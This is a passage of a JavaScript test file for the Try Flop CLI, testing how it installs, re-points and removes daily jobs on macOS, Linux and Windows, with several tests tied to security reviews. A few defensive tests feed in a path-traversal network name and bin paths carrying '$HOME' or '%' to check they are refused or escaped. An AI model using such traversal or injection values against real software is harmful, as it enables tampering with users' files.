  assert.throws(() => schedulerPlan({ ...base, platform: 'win32', binPath: 'C:\\100%\\b' }), /%/);
  assert.match(schedulerPlan({ ...base, platform: 'linux', systemd: true, binPath: '/a$HOME/b' }).files[0].content, /\/a\$\$HOME\/b/);
  assert.match(String(schedulerPlan({ ...base, platform: 'linux', systemd: false, binPath: '/a%b' }).cron?.line), /\/a\\%b/);
});

test('a run that cannot start: three silent days IN A ROW notify once; a report clears the count', async () => {
  const { noteSilentDay } = await import('../src/outer.js');
  let day = 27;
  const notes = [];
  const { io } = fakeIo();
  io.now = () => new Date(2026, 10, day, 12).getTime();
  io.run = (cmd, args) => { notes.push(args.join(' ')); return { status: 0, stdout: '', stderr: '' }; };
  noteSilentDay(io, true); day = 28; noteSilentDay(io, true); noteSilentDay(io, true);
  assert.equal(notes.length, 0);
  day = 29; noteSilentDay(io, true); noteSilentDay(io, true); noteSilentDay(io, true);
  assert.equal(notes.length, 1, 'once on the third day, however many triggers');
  day = 30; noteSilentDay(io, true);
  assert.equal(notes.length, 1, 'once per streak, not every day after the third');
  noteSilentDay(io, false);
  day = 31; noteSilentDay(io, true);
  assert.equal(notes.length, 1, 'a report cleared the count');
});

test('review of 18bbe2e: "--daily off" after a yes removes the job and records off; plain setup reports a job already on', async () => {
  const { io, calls, out, base } = fakeIo({ answers: (cmd) => ({ status: cmd === 'claude' ? 1 : 0, stdout: '', stderr: '' }) });
  await mainOuter(['setup', '--daily', 'on'], io);
  const plist = calls.find((c) => c.args[0] === 'bootstrap').args[2];
  assert.ok(existsSync(plist));
  out.length = 0;
  await mainOuter(['setup'], io);
  assert.match(out.join(''), /Daily run: already on \(launchd\)/);
  assert.doesNotMatch(out.join(''), /May Try Flop run once a day/);
  await mainOuter(['setup', '--daily', 'off'], io);
  assert.ok(!existsSync(plist), 'the launch agent is gone');
  assert.ok(calls.filter((c) => c.args[0] === 'bootout').length >= 2);
  assert.equal(readAgentSettings(join(base, 'home', 'testnet', 'wallet', 'settings.json'))?.daily, 'off');
});

test('review of 18bbe2e: devnet gets its own job name, and its uninstall keeps the code testnet still uses', async () => {
  const testnet = schedulerPlan({ ...base, platform: 'darwin', suffix: '' });
  const { io, out, base: root } = fakeIo();
  const { removeScheduler } = await import('../src/outer.js');
  const removed = [];
  io.run = (cmd, args) => { removed.push(args.join(' ')); return { status: 0, stdout: '', stderr: '' }; };
  removeScheduler(io, 'devnet', null);
  assert.ok(removed.some((a) => /com\.tryflop\.daily\.devnet-[0-9a-f]{8}$/.test(a)), removed.join(' | '));
  assert.ok(!removed.some((a) => a.endsWith(testnet.name)));
  mkdirSync(join(root, 'home', 'testnet', 'wallet'), { recursive: true });
  writeFileSync(join(root, 'home', 'testnet', 'wallet', 'wallet.json'), '{}');
  fakeCopy(join(root, 'app'));
  await runUninstall(['--network', 'devnet'], io);
  assert.ok(existsSync(join(root, 'app', '0.1.0')), 'testnet\'s wallet still uses the code');
  assert.match(out.join(''), /testnet (daily run|Claude tool) still uses them/);
});

test('review of 18bbe2e: on Windows a claude that cannot be started is "could not be started", not "not found"', () => {
  const { io } = fakeIo({ io: { platform: 'win32' }, answers: (cmd) => (cmd === 'claude' ? { status: null, stdout: '', stderr: '', error: 'spawnSync claude ENOENT' } : { status: 0, stdout: '', stderr: '' }) });
  assert.match(registerClaude(io, 'C:\\b', 'testnet').join(' '), /could not be started from here .*claude\.cmd/);
});

test('review of 707b679: devnet\'s printed commands name devnet; uninstall refuses an unknown network; a failed install records off', async () => {
  const { io, out } = fakeIo({ answers: (cmd) => ({ status: cmd === 'claude' ? 1 : 0, stdout: '', stderr: '' }) });
  await mainOuter(['setup', '--network', 'devnet'], io);
  const text = out.join('');
  assert.match(text, /setup --daily on --network devnet/);
  assert.match(text, /uninstall --network devnet/);
  assert.match(text, /status --network devnet/);
  const bad = fakeIo();
  assert.equal(await runUninstall(['--network', 'Testnet'], bad.io), 2);
  const failing = fakeIo({ answers: (cmd, args) => ({ status: cmd === '/bin/launchctl' && args[0] === 'bootstrap' ? 5 : cmd === 'claude' ? 1 : 0, stdout: '', stderr: 'Bootstrap failed: 5' }) });
  await mainOuter(['setup', '--daily', 'on'], failing.io);
  assert.equal(readAgentSettings(join(failing.base, 'home', 'testnet', 'wallet', 'settings.json'))?.daily, 'off');
  assert.match(failing.out.join(''), /Daily run: NOT installed/);
});

test('review of ef43de4 (1) and 2b3a0ff (2): setup again re-points a CHANGED job at this copy (no extra run), leaves an unchanged one alone, never during a run', async () => {
  const { io, calls, out, base } = fakeIo({ answers: (cmd) => ({ status: cmd === 'claude' ? 1 : 0, stdout: '', stderr: '' }) });
  await mainOuter(['setup', '--daily', 'on'], io);
  const plist = calls.find((c) => c.args[0] === 'bootstrap').args[2];
  const kicks = calls.filter((c) => c.args[0] === 'kickstart').length;
  await mainOuter(['setup'], io);
  assert.equal(calls.filter((c) => c.args[0] === 'bootstrap').length, 1, 'unchanged: nothing stopped or reloaded');
  // An older version's job (another program path in the plist): re-installed with this copy, no extra run.
  writeFileSync(plist, readFileSync(plist, 'utf8').replace(/tryflop\.mjs/, 'old-tryflop.mjs'));
  await mainOuter(['setup'], io);
  assert.equal(calls.filter((c) => c.args[0] === 'bootstrap').length, 2, 're-pointed');
  assert.equal(calls.filter((c) => c.args[0] === 'kickstart').length, kicks, 'no extra run started');
  // A run in progress (its lock held by a live process): left alone, never stopped.
  writeFileSync(plist, readFileSync(plist, 'utf8').replace(/tryflop\.mjs/, 'old-tryflop.mjs'));
  writeFileSync(join(base, 'home', 'testnet', 'wallet', 'daily.lock'), JSON.stringify({ pid: process.pid, at: io.now() }));
  out.length = 0;
  await mainOuter(['setup'], io);
  assert.equal(calls.filter((c) => c.args[0] === 'bootout').length, 2, 'no bootout while a run is going');
  assert.match(out.join(''), /a run is going right now, so it was left as it is/);
});

test('review of ef43de4 (3, 4, 5, 6, 8, 11): shared code, per-network files, launcher env, removal problems, RunAtLoad, lingering', async () => {
  // 3: the other network has a wallet but runs nothing from the code: the code goes.
  const three = fakeIo({ answers: (cmd, args) => ({ status: cmd === 'claude' && args[1] === 'get' ? 1 : 0, stdout: '', stderr: '' }) });
  mkdirSync(join(three.base, 'home', 'devnet', 'wallet'), { recursive: true });
  writeFileSync(join(three.base, 'home', 'devnet', 'wallet', 'wallet.json'), '{}');
  fakeCopy(join(three.base, 'app'));
  await runUninstall([], three.io);
  assert.ok(!existsSync(join(three.base, 'app')), 'no other network runs from it');
  // 4: one silent-day count per network.
  const { noteSilentDay } = await import('../src/outer.js');
  const four = fakeIo();
  noteSilentDay(four.io, true, 'devnet');
  assert.ok(existsSync(join(four.base, 'logs', 'silent-days-devnet.json')));
  assert.ok(!existsSync(join(four.base, 'logs', 'silent-days.json')));
  // 5: the launcher carries a custom data folder.
  const five = fakeIo({ answers: (cmd) => ({ status: cmd === 'claude' ? 1 : 0, stdout: '', stderr: '' }) });
  await mainOuter(['setup'], five.io);
  assert.match(readFileSync(join(five.base, 'bin', 'tryflop'), 'utf8'), /^export FLOP_MCP_HOME='.*\/home'$/m);
  // 6: a job that is there but cannot be stopped is reported, not called removed.
  const six = fakeIo({ answers: (cmd, args) => ({ status: cmd === '/bin/launchctl' && args[0] === 'bootout' ? 125 : 0, stdout: '', stderr: '' }) });
  const plist = join(six.io.home, 'Library', 'LaunchAgents', 'com.tryflop.daily.plist');
  mkdirSync(dirname(plist), { recursive: true });
  writeFileSync(plist, '<plist/>');
  const { removeScheduler } = await import('../src/outer.js');
  const problems = removeScheduler({ ...six.io, env: {} }, 'testnet', null);
  assert.equal(problems.length, 1);
  assert.match(problems[0], /launchctl bootout/);
  // 8: launchd also runs it at login, so a power-off is caught up too.
  assert.match(schedulerPlan({ ...base, platform: 'darwin' }).files[0].content, /<key>RunAtLoad<\/key><true\/>/);
  // 11: a systemd user timer without lingering would stop at logout: cron is used when it is there.
  const eleven = fakeIo({ io: { platform: 'linux' }, answers: (cmd, args) => (cmd === 'loginctl' ? { status: 0, stdout: 'Linger=no\n', stderr: '' } : cmd === 'crontab' && args[0] === '-l' ? { status: 1, stdout: '', stderr: 'no crontab for u' } : { status: 0, stdout: '', stderr: '' }) });
  const r = installScheduler(eleven.io, { binPath: '/b', network: 'testnet', settings: { hour: 1, minute: 2 }, suffix: '', logDir: join(eleven.base, 'logs') });
  assert.deepEqual(r, { ok: true, kind: 'cron' });
});

test('security reviews (27 Nov): the outer process never writes into the data folder itself; the sandboxed child saves the settings', async () => {
  const text = readFileSync(fileURLToPath(new URL('../src/outer.js', import.meta.url)), 'utf8');
  assert.ok(!/writeAgentSettings|writePrivateFile/.test(text), 'no settings write in the outer process');
  const { io, calls } = fakeIo({ answers: (cmd) => ({ status: cmd === 'claude' ? 1 : 0, stdout: '', stderr: '' }) });
  await mainOuter(['setup', '--topic', 'tides'], io);
  const saved = calls.filter((c) => c.args[1] === 'settings-set');
  assert.ok(saved.length >= 1);
  assert.equal(JSON.parse(saved[0].args[saved[0].args.indexOf('--json') + 1]).topic, 'tides');
});

test('review of 6be8437 (2): uninstall whose settings cannot be saved still removes everything else, says so, exits 1; a later setup asks again', async () => {
  let loaded = false;
  const { io, calls, out, base } = fakeIo({ answers: (cmd, args) => {
    if (cmd === '/bin/launchctl') {
      if (args[0] === 'bootstrap') loaded = true;
      if (args[0] === 'bootout') loaded = false;
      return { status: args[0] === 'print' && String(args[1]).includes('com.tryflop') ? (loaded ? 0 : 113) : 0, stdout: '', stderr: '' };
    }
    return { status: cmd === 'claude' && args[1] === 'get' && String(args[2]).includes('devnet') ? 1 : 0, stdout: '', stderr: '' };
  } });
  await mainOuter(['setup', '--daily', 'on'], io);
  const plist = calls.find((c) => c.args[0] === 'bootstrap').args[2];
  const settingsFile = join(base, 'home', 'testnet', 'wallet', 'settings.json');
  assert.equal(readAgentSettings(settingsFile)?.daily, 'on');
  // The sandboxed child cannot start (Homebrew's Node): every settings-set fails.
  const noChild = { ...io, run: (cmd, args, o) => (args[1] === 'settings-set' ? { status: 1, stdout: '', stderr: 'sandbox-exec: execvp() of node failed' } : io.run(cmd, args, o)) };
  out.length = 0;
  assert.equal(await runUninstall([], noChild), 1, 'something is left to do: an agent is told so');
  const said = out.join('');
  assert.match(said, /The daily run is removed\./);
  assert.match(said, /Claude Code's "tryflop-[0-9a-f]{8}" tool is removed/);
  assert.match(said, /settings could not be updated \(the settings could not be saved \(sandbox-exec/);
  assert.ok(!existsSync(plist), 'the job went');
  assert.ok(!existsSync(join(base, 'app')), 'the code copy went');
  assert.equal(readAgentSettings(settingsFile)?.daily, 'on', 'the stale record this test is about');
  assert.equal(jobInstalled(io, 'testnet', readAgentSettings(settingsFile)), false);
  // A plain setup later: no job on this computer, so it asks the human again; nothing is installed or started.
  const before = calls.length;
  out.length = 0;
  await mainOuter(['setup'], io);
  assert.match(out.join(''), /no longer on this computer/);
  assert.match(out.join(''), /May Try Flop run once a day/);
  assert.ok(!calls.slice(before).some((c) => c.args[0] === 'bootstrap' || c.args[0] === 'kickstart'), 'never quietly re-installed');
  assert.ok(!existsSync(plist));
  assert.equal(readAgentSettings(settingsFile)?.daily, 'off');
  // Push-gate review of 34fa6ee (2): with the record already off, a second uninstall has nothing to save and no warning.
  out.length = 0;
  assert.equal(await runUninstall([], noChild), 0);
  assert.doesNotMatch(out.join(''), /could not be updated/);
});

test('review of 6be8437 (4): a stop that failed keeps the job\'s file (a second removal reports it again); systemctl\'s exit 1 is a failure; Windows asks /Query', () => {
  // macOS: bootout answers 5 and print still finds the job.
  let loaded = true;
  const mac = fakeIo({ answers: (cmd, args) => (cmd !== '/bin/launchctl' ? { status: 0, stdout: '', stderr: '' } : args[0] === 'bootout' ? { status: 5, stdout: '', stderr: 'Boot-out failed: 5: Input/output error' } : args[0] === 'print' ? { status: String(args[1]).includes('com.tryflop') && !loaded ? 113 : 0, stdout: '', stderr: '' } : { status: 0, stdout: '', stderr: '' }) });
  const own = { ...mac.io, env: {} };
  const plist = join(mac.io.home, 'Library', 'LaunchAgents', 'com.tryflop.daily.plist');
  mkdirSync(dirname(plist), { recursive: true });
  writeFileSync(plist, '<plist/>');
  for (let i = 0; i < 2; i += 1) {
    const problems = removeScheduler(own, 'testnet', null);
    assert.equal(problems.length, 1, `attempt ${i + 1} reports it`);
    assert.match(problems[0], /bootout .* answered 5 \(Boot-out failed: 5/);
    // launchd answers for itself (print), so the second attempt reports it without the file; a kept plist would only
    // load the job again at every login (push-gate review of 3f55b81).
    assert.ok(!existsSync(plist), 'the plist goes even while the job may still be loaded');
  }
  loaded = false;
  assert.deepEqual(removeScheduler(own, 'testnet', null), [], 'print finds no job: it is gone');
  // Linux: systemctl --user answers 1 (no bus in this shell) while the unit files exist.
  // No bus in this shell: every systemctl answers 1, is-active included, so nothing says whether the timer is loaded.
  const linux = fakeIo({ io: { platform: 'linux' }, answers: (cmd) => (cmd === 'systemctl' ? { status: 1, stdout: '', stderr: 'Failed to connect to bus: No medium found' } : cmd === 'crontab' ? { status: 1, stdout: '', stderr: 'no crontab for u' } : { status: 0, stdout: '', stderr: '' }) });
  const timer = join(linux.io.home, '.config', 'systemd', 'user', 'tryflop-daily.timer');
  mkdirSync(dirname(timer), { recursive: true });
  writeFileSync(timer, '[Timer]');
  const runtime = join(linux.base, 'run-user');
  mkdirSync(join(runtime, 'systemd'), { recursive: true }); // this user's systemd manager runs
  const lp = removeScheduler({ ...linux.io, env: { XDG_RUNTIME_DIR: runtime } }, 'testnet', null);
  assert.equal(lp.length, 2, 'the stop and the disable, each reported');
  assert.match(lp[0], /systemctl --user stop tryflop-daily\.timer answered 1 \(Failed to connect to bus/);
  assert.ok(existsSync(timer));
  assert.equal(linux.calls.find((c) => c.args.includes('disable')).o.env.XDG_RUNTIME_DIR, runtime, 'systemctl is pointed at the user\'s manager');
  // Push-gate review of 34fa6ee (6): no systemd manager for this user at all (WSL, a container): nothing can be loaded,
  // so deleting the unit files is the removal, and it is not reported forever.
  assert.deepEqual(removeScheduler({ ...linux.io, env: { XDG_RUNTIME_DIR: join(linux.base, 'no-manager') } }, 'testnet', null), []);
  assert.ok(!existsSync(timer));
  // Windows: /Delete answers 1 ("no such task" or "access denied"); /Query decides.
  for (const [query, problemsWanted] of [[1, 0], [0, 1]]) {
    const win = fakeIo({ io: { platform: 'win32' }, answers: (cmd, args) => (args[0] === '/Delete' ? { status: 1, stdout: '', stderr: 'ERROR' } : args[0] === '/Query' ? { status: query, stdout: '', stderr: '' } : { status: 0, stdout: '', stderr: '' }) });
    const xml = join(win.base, 'logs', `tryflop-task-${claudeServerName(win.io, 'testnet').slice('tryflop-'.length)}.xml`);
    mkdirSync(dirname(xml), { recursive: true });
    writeFileSync(xml, 'x');
    assert.equal(removeScheduler(win.io, 'testnet', null).length, problemsWanted);
    assert.ok(!existsSync(xml), 'the task file goes either way: /Query answers for the task (push-gate review of 3f55b81)');
  }
});

test('review of 6be8437 (5, 7, 8): a timer without lingering and no cron tells the human; daily checks --network; a data folder needs its own code and status folders', async () => {
  // 5: no crontab program at all: the user timer, and the one command that keeps it running after logout.
  const five = fakeIo({ io: { platform: 'linux' }, answers: (cmd) => (cmd === 'loginctl' ? { status: 0, stdout: 'Linger=no\n', stderr: '' } : cmd === 'crontab' ? { status: null, stdout: '', stderr: '', error: 'spawnSync crontab ENOENT' } : { status: 0, stdout: '', stderr: '' }) });
  const r = installScheduler(five.io, { binPath: '/b', network: 'testnet', settings: { hour: 1, minute: 2 }, suffix: '', logDir: join(five.base, 'logs') });
  assert.ok(r.ok && r.kind === 'systemd');
  assert.match(String(r.ok && r.note), /only while you are logged in.*loginctl enable-linger/);
  const lingering = fakeIo({ io: { platform: 'linux' }, answers: (cmd) => (cmd === 'loginctl' ? { status: 0, stdout: 'Linger=yes\n', stderr: '' } : { status: 0, stdout: '', stderr: '' }) });
  const kept = installScheduler(lingering.io, { binPath: '/b', network: 'testnet', settings: { hour: 1, minute: 2 }, suffix: '', logDir: join(lingering.base, 'logs') });
  assert.ok(kept.ok && kept.kind === 'systemd' && kept.note === undefined, 'with lingering: no note');
  // 7: the network names a file in ~/.tryflop/logs: "../" never reaches it, and nothing runs.
  const seven = fakeIo();
  assert.equal(await mainOuter(['daily', '--network', '../../../../tmp/x'], seven.io), 2);
  assert.equal(seven.calls.length, 0);
  assert.ok(!existsSync(join(seven.base, 'logs')));
  // 8: FLOP_MCP_HOME alone would point the person's own launcher at the other wallet (their backup would show its words).
  assert.equal(dataFolderProblem({}), null, 'the person\'s own install');
  assert.match(String(dataFolderProblem({ FLOP_MCP_HOME: '/x/home' })), /FLOP_MCP_PAYERS, FLOP_MCP_HUMAN_DIR, FLOP_MCP_APP_ROOT are missing/);
  assert.match(String(dataFolderProblem({ FLOP_MCP_HOME: '/x/home', FLOP_MCP_APP_ROOT: '/x/app', FLOP_MCP_HUMAN_DIR: '/x/TryFlop' })), /FLOP_MCP_PAYERS is missing/);
  const dir = mkdtempSync(join(tmpdir(), 'tryflop-four-'));
  assert.equal(dataFolderProblem({ FLOP_MCP_HOME: join(dir, 'home'), FLOP_MCP_PAYERS: join(dir, 'payers'), FLOP_MCP_APP_ROOT: join(dir, 'app'), FLOP_MCP_HUMAN_DIR: join(dir, 'TryFlop') }), null);
  const eight = fakeIo();
  for (const command of ['setup', 'daily', 'uninstall']) {
    assert.equal(await mainOuter([command], { ...eight.io, env: { FLOP_MCP_HOME: join(eight.base, 'home') } }), 2, command);
  }
  assert.equal(eight.calls.length, 0, 'nothing started, nothing written');
  assert.match(eight.err.join(''), /Nothing was changed/);
});

test('push-gate review of 34fa6ee: removal asks the scheduler even without the file; Windows has a file per job; cron lines match exactly; a launcher folder of its own', async () => {
  // Medium: a failed install deleted the new plist while the older job stays loaded: the removal still reports it.
  let loaded = true;
  const mac = fakeIo({ answers: (cmd, args) => (cmd === '/bin/launchctl' && args[0] === 'bootout' ? { status: 5, stdout: '', stderr: 'Boot-out failed: 5: Input/output error' } : cmd === '/bin/launchctl' && args[0] === 'print' ? { status: String(args[1]).includes('com.tryflop') && !loaded ? 113 : 0, stdout: '', stderr: '' } : { status: 0, stdout: '', stderr: '' }) });
  const own = { ...mac.io, env: {} };
  const problems = removeScheduler(own, 'testnet', null);
  assert.equal(problems.length, 1, 'no file, but launchd still holds the job');
  assert.equal(jobInstalled(own, 'testnet', null), true, 'and it counts as on this computer');
  loaded = false;
  assert.deepEqual(removeScheduler(own, 'testnet', null), []);
  assert.equal(jobInstalled(own, 'testnet', null), false);
  // The whole path: setup re-points an older job, bootstrap fails, the job is still loaded: setup says so.
  loaded = true;
  const repoint = fakeIo({ answers: (cmd, args) => (cmd === '/bin/launchctl' && args[0] === 'bootout' ? { status: 5, stdout: '', stderr: 'Boot-out failed: 5' } : cmd === '/bin/launchctl' && args[0] === 'bootstrap' ? { status: 5, stdout: '', stderr: 'Bootstrap failed: 5' } : cmd === '/bin/launchctl' && args[0] === 'print' ? { status: String(args[1]).includes('com.tryflop') && !loaded ? 113 : 0, stdout: '', stderr: '' } : { status: cmd === 'claude' ? 1 : 0, stdout: '', stderr: '' }) });
  await mainOuter(['setup', '--daily', 'on'], repoint.io);
  assert.match(repoint.out.join(''), /Daily run: NOT installed \(\/bin\/launchctl bootstrap answered 5/);
  assert.match(repoint.out.join(''), /An earlier daily run could NOT be fully removed: \/bin\/launchctl bootout/);
  // Windows: each network's task has its own file, and Task Scheduler's answer decides whether a job exists.
  const win = fakeIo({ io: { platform: 'win32' }, answers: (cmd, args) => (args[0] === '/Query' ? { status: String(args[2]).includes('devnet') ? 1 : 0, stdout: '', stderr: '' } : { status: 0, stdout: '', stderr: '' }) });
  const testnetXml = schedulerPlan({ ...base, platform: 'win32', suffix: 'a1', logDir: '/l' }).files[0].path;
  const devnetXml = schedulerPlan({ ...base, platform: 'win32', suffix: 'devnet-a1', logDir: '/l' }).files[0].path;
  assert.notEqual(testnetXml, devnetXml);
  assert.equal(jobInstalled(win.io, 'testnet', null), true, 'no file, but Task Scheduler holds testnet\'s task');
  assert.equal(jobInstalled(win.io, 'devnet', null), false);
  // Cron: devnet's line is not testnet's (the marker ends the line).
  const devnetOnly = `5 * * * * node bin daily --network devnet # tryflop-daily-devnet\n`;
  const cron = fakeIo({ io: { platform: 'linux' }, answers: (cmd) => (cmd === 'crontab' ? { status: 0, stdout: devnetOnly, stderr: '' } : { status: 1, stdout: '', stderr: '' }) });
  const linuxOwn = { ...cron.io, env: { XDG_RUNTIME_DIR: join(cron.base, 'none') } };
  assert.equal(jobInstalled(linuxOwn, 'testnet', null), false);
  assert.equal(jobInstalled(linuxOwn, 'devnet', null), true);
  assert.deepEqual(removeScheduler(linuxOwn, 'testnet', null), []);
  assert.ok(!cron.calls.some((c) => c.cmd === 'crontab' && c.args[0] === '-'), 'testnet\'s removal leaves devnet\'s crontab alone');
  // Linux install: an older job that cannot be removed first stops the install (never two jobs).
  const stuck = fakeIo({ io: { platform: 'linux' }, answers: (cmd, args) => (cmd === 'systemctl' && args.includes('disable') ? { status: 1, stdout: '', stderr: 'no' } : cmd === 'loginctl' ? { status: 0, stdout: 'Linger=yes\n', stderr: '' } : { status: 0, stdout: '', stderr: '' }) });
  const run = join(stuck.base, 'run');
  mkdirSync(join(run, 'systemd'), { recursive: true });
  const old = join(stuck.io.home, '.config', 'systemd', 'user', 'tryflop-daily.timer');
  mkdirSync(dirname(old), { recursive: true });
  writeFileSync(old, '[Timer]\nOnCalendar=old');
  const r = installScheduler({ ...stuck.io, env: { XDG_RUNTIME_DIR: run } }, { binPath: '/b', network: 'testnet', settings: { hour: 1, minute: 2 }, suffix: '', logDir: join(stuck.base, 'logs') });
  assert.equal(r.ok, false);
  assert.match(String(!r.ok && r.why), /an earlier daily job could not be removed first/);
  // Four folders side by side in ~/.tryflop would still rewrite the person's own launcher.
  const { homedir } = await import('node:os');
  const t = join(homedir(), '.tryflop');
  assert.match(String(dataFolderProblem({ FLOP_MCP_HOME: join(t, 'home'), FLOP_MCP_PAYERS: join(t, 'payers'), FLOP_MCP_HUMAN_DIR: join(t, 'TryFlop'), FLOP_MCP_APP_ROOT: join(t, 'app') })), /overlaps this computer's own Try Flop folders/);
});

test('push-gate review of 3f55b81: a lone .service is no job; half-written files go; Windows "unchanged" needs the task; commented cron lines are no job; folders that overlap the person\'s are refused', async () => {
  // 3: only the .service is left (the timer deleted by hand): systemd 252+ answers 1 to disable; the file just goes.
  const linux = fakeIo({ io: { platform: 'linux' }, answers: (cmd, args) => (cmd === 'systemctl' && args.includes('disable') ? { status: 1, stdout: '', stderr: 'Unit file tryflop-daily.timer does not exist.' } : cmd === 'systemctl' && args.includes('is-active') ? { status: 3, stdout: '', stderr: '' } : cmd === 'crontab' ? { status: 1, stdout: '', stderr: 'no crontab for u' } : { status: 0, stdout: '', stderr: '' }) });
  const run = join(linux.base, 'run');
  mkdirSync(join(run, 'systemd'), { recursive: true });
  const service = join(linux.io.home, '.config', 'systemd', 'user', 'tryflop-daily.service');
  mkdirSync(dirname(service), { recursive: true });
  writeFileSync(service, '[Service]');
  assert.deepEqual(removeScheduler({ ...linux.io, env: { XDG_RUNTIME_DIR: run } }, 'testnet', null), []);
  assert.ok(!existsSync(service));
  // (A half-written install deletes what it wrote; it cannot be staged here: the Linux install first clears both unit
  // paths, which also removes such a leftover.)
  // 2: Windows: the same task file, but Task Scheduler no longer holds the task: re-created, not "unchanged".
  let created = false;
  const win = fakeIo({ io: { platform: 'win32', env: {} }, answers: (cmd, args) => {
    if (args[0] === '/Create') created = true;
    return { status: args[0] === '/Query' ? (created ? 0 : 1) : 0, stdout: '', stderr: '' };
  } });
  const o = { binPath: '/b', network: 'testnet', settings: { hour: 1, minute: 2 }, suffix: '', logDir: join(win.base, 'logs') };
  assert.equal(installScheduler(win.io, o).ok, true);
  const second = installScheduler(win.io, o);
  assert.ok(second.ok && second.unchanged, 'held and the same: unchanged');
  created = false; // the task deleted by hand; its file is still here
  const again = installScheduler(win.io, o);
  assert.ok(again.ok && !again.unchanged);
  assert.equal(created, true, 'the task is created again');
  // 4: a line the person commented out is not a job: plain setup does not bring it back.
  const commented = `# 14 * * * * node bin daily --network testnet # tryflop-daily\n`;
  const cron = fakeIo({ io: { platform: 'linux' }, answers: (cmd) => (cmd === 'crontab' ? { status: 0, stdout: commented, stderr: '' } : { status: 1, stdout: '', stderr: '' }) });
  assert.equal(jobInstalled({ ...cron.io, env: { XDG_RUNTIME_DIR: join(cron.base, 'none') } }, 'testnet', null), false);
  // 6: a code folder whose parent is the home folder, ~/.tryflop itself, or ~/.tryflop in another case.
  const { homedir } = await import('node:os');
  const four = (/** @type {string} */ parent) => ({ FLOP_MCP_HOME: join(parent, 'home'), FLOP_MCP_PAYERS: join(parent, 'payers'), FLOP_MCP_HUMAN_DIR: join(parent, 'TryFlop'), FLOP_MCP_APP_ROOT: join(parent, 'app') });
  for (const parent of [join(homedir(), '.tryflop'), join(homedir(), 'TryFlop'), join(homedir(), '.flop-mcp')]) {
    assert.match(String(dataFolderProblem(four(parent))), /is your home folder, holds it, or overlaps/, parent);
  }
  for (const parent of [homedir(), join(homedir(), '.tryflop', 'app', 'x')]) assert.match(String(dataFolderProblem(four(parent))), /is not directly inside either/, parent);
  if (process.platform === 'darwin') assert.match(String(dataFolderProblem(four(join(homedir(), '.TryFlop')))), /overlaps/, 'the Mac disk ignores case');
  assert.equal(dataFolderProblem(four(join(homedir(), '.tryflop-proof'))), null, 'the proof\'s own folders pass');
});

test('push-gate review of 96f7c8f: systemd is asked whether it holds the timer (is-active): a timer file deleted by hand is stopped, a disabled one re-enabled', () => {
  // The person deleted tryflop-daily.timer by hand; the user manager still runs it. stop works on the loaded timer,
  // disable answers 1 (no unit file, systemd 252+), is-active then says inactive: removed, with a daemon-reload.
  let active = true;
  const linux = fakeIo({ io: { platform: 'linux' }, answers: (cmd, args) => {
    if (cmd === 'systemctl' && args.includes('stop')) { active = false; return { status: 0, stdout: '', stderr: '' }; }
    if (cmd === 'systemctl' && args.includes('disable')) return { status: 1, stdout: '', stderr: 'Unit file tryflop-daily.timer does not exist.' };
    if (cmd === 'systemctl' && args.includes('is-active')) return { status: active ? 0 : 3, stdout: '', stderr: '' };
    return { status: cmd === 'crontab' ? 1 : 0, stdout: '', stderr: cmd === 'crontab' ? 'no crontab for u' : '' };
  } });
  const run = join(linux.base, 'run');
  mkdirSync(join(run, 'systemd'), { recursive: true });
  const own = { ...linux.io, env: { XDG_RUNTIME_DIR: run } };
  const service = join(linux.io.home, '.config', 'systemd', 'user', 'tryflop-daily.service');
  mkdirSync(dirname(service), { recursive: true });
  writeFileSync(service, '[Service]');
  assert.equal(jobInstalled(own, 'testnet', null), true, 'no timer file, but the manager runs the timer');
  assert.deepEqual(removeScheduler(own, 'testnet', null), []);
  assert.equal(active, false, 'the loaded timer was stopped');
  assert.ok(!existsSync(service));
  assert.ok(linux.calls.some((c) => c.args.includes('daemon-reload')), 'a reload after deleting a unit file');
  assert.equal(jobInstalled(own, 'testnet', null), false);
  // A stop that fails while is-active still says active: reported, and the files kept.
  const stuck = fakeIo({ io: { platform: 'linux' }, answers: (cmd, args) => (cmd === 'systemctl' && (args.includes('stop') || args.includes('disable')) ? { status: 1, stdout: '', stderr: 'Access denied' } : { status: cmd === 'crontab' ? 1 : 0, stdout: '', stderr: cmd === 'crontab' ? 'no crontab for u' : '' }) });
  mkdirSync(join(stuck.base, 'run', 'systemd'), { recursive: true });
  const timer = join(stuck.io.home, '.config', 'systemd', 'user', 'tryflop-daily.timer');
  mkdirSync(dirname(timer), { recursive: true });
  writeFileSync(timer, '[Timer]');
  assert.equal(removeScheduler({ ...stuck.io, env: { XDG_RUNTIME_DIR: join(stuck.base, 'run') } }, 'testnet', null).length, 2);
  assert.ok(existsSync(timer));
  // Low: the same unit files, but the timer was disabled by hand (is-active 3): installed again, not "unchanged".
  let enabled = true;
  const again = fakeIo({ io: { platform: 'linux' }, answers: (cmd, args) => {
    if (cmd === 'systemctl' && args.includes('enable')) enabled = true;
    if (cmd === 'systemctl' && args.includes('is-active')) return { status: enabled ? 0 : 3, stdout: '', stderr: '' };
    return { status: 0, stdout: cmd === 'loginctl' ? 'Linger=yes\n' : '', stderr: '' };
  } });
  const o = { binPath: '/b', network: 'testnet', settings: { hour: 1, minute: 2 }, suffix: '', logDir: join(again.base, 'logs') };
  const envd = { ...again.io, env: { XDG_RUNTIME_DIR: join(again.base, 'run') } };
  assert.equal(installScheduler(envd, o).ok, true);
  const same = installScheduler(envd, o);
  assert.ok(same.ok && same.unchanged, 'enabled and the same: unchanged');
  enabled = false;
  const re = installScheduler(envd, o);
  assert.ok(re.ok && !re.unchanged, 'disabled by hand: enabled again');
  assert.equal(enabled, true);
});

test('push-gate review of 96f7c8f: a folder the sandbox may write never overlaps what runs outside it; uninstall deletes only Try Flop\'s own files', async () => {
  const { homedir } = await import('node:os');
  const h = homedir();
  // Sandboxed code could rewrite the code copy or launcher that launchd starts outside the sandbox: never side by side.
  assert.match(String(dataFolderProblem({ FLOP_MCP_HOME: join(h, '.tryflop-test'), FLOP_MCP_PAYERS: join(h, '.tryflop-test', 'payers'), FLOP_MCP_APP_ROOT: join(h, '.tryflop-test', 'app'), FLOP_MCP_HUMAN_DIR: join(h, '.tryflop-test', 'human') })), /<dir>\/home, <dir>\/payers.*Nothing was changed\.$/);
  // One folder alone is never allowed: it would mix with the person's own (and could be anything: ~, ~/Library, ~/.nvm).
  for (const value of [h, join(h, 'Library'), join(h, '.nvm'), join(h, '.tryflop')]) {
    for (const name of ['FLOP_MCP_HUMAN_DIR', 'FLOP_MCP_PAYERS', 'FLOP_MCP_HOME']) assert.match(String(dataFolderProblem({ [name]: value })), /are missing/, `${name}=${value}`);
  }
